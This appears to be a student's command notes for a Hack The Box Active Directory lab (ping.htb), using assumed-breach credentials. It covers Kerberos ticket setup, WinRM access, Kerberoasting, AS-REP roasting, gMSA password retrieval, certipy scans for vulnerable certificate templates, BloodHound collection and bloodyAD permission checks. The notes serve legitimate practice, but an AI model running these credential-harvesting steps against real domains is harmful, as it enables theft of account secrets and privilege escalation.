1. enum
nxc smb dc1.ping.htb --generate-hosts-file hosts

nxc smb dc1.ping.htb --generate-krb5-file krb5.conf

// time skew error KRB_AP_ERR_SKEW 
ntpdate dc1.ping.htb

// -k is use kerberos auth
nxc smb dc1.ping.htb -u c.roberts -p AssumedBreach123 -k

// reffer to win secure book
getTGT.py ping.htb/c.roberts:AssumedBreach123

// check enum winrm
KRB5CCNAME=c.roberts.ccache evil-winrm-py -i dc1.ping.htb -k

// known what https://www.ibm.com/think/topics/kerberoasting
nxc ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k --kerberoast kerberoastLDAP

// as rep roast
nxc ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k --asreproast asreproastLDAP

// https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/group-managed-service-accounts/group-managed-service-accounts/group-managed-service-accounts-overview
nxc ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k --gmsa

// show there’s a certificate authority set up on this DC and the CA name
nxc ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k -M adcs

// ECS 
KRB5CCNAME=c.roberts.ccache certipy find -vulnerable -stdout -k -target dc1.ping.htb -dc-host dc1.ping.htb -ns 10.129.245.56

// bloodhoud
/*
1. bloodhoud-ce-py seems collect less imformation than rusthoud
2. bloodhoud-ce is just a Gui that I thank it is ugly
3. nxc ldap --bloodhound use bloodhoud-ce too
*/
KRB5CCNAME=c.roberts.ccache bloodhound-ce-python -d ping.htb -k -u c.roberts -p AssumedBreach123 --auth-method kerberos  -ns 10.129.245.56 --zip --use-ldaps

// another way to show dc list in forest 
nxc ldap dc1.ping.htb -u C.Roberts -p AssumedBreach123 -k --dc-list

// show current user group
nxc ldap dc1.ping.htb -u C.Roberts -p AssumedBreach123 -k -M groupmembership -o USER=C.Roberts
nxc ldap dc1.ping.htb -u C.Roberts -p AssumedBreach123 -k --groups "IT"

// bloodyad
KRB5CCNAME=c.roberts.ccache bloodyAD --host DC1.ping.htb -d ping.htb -k get writable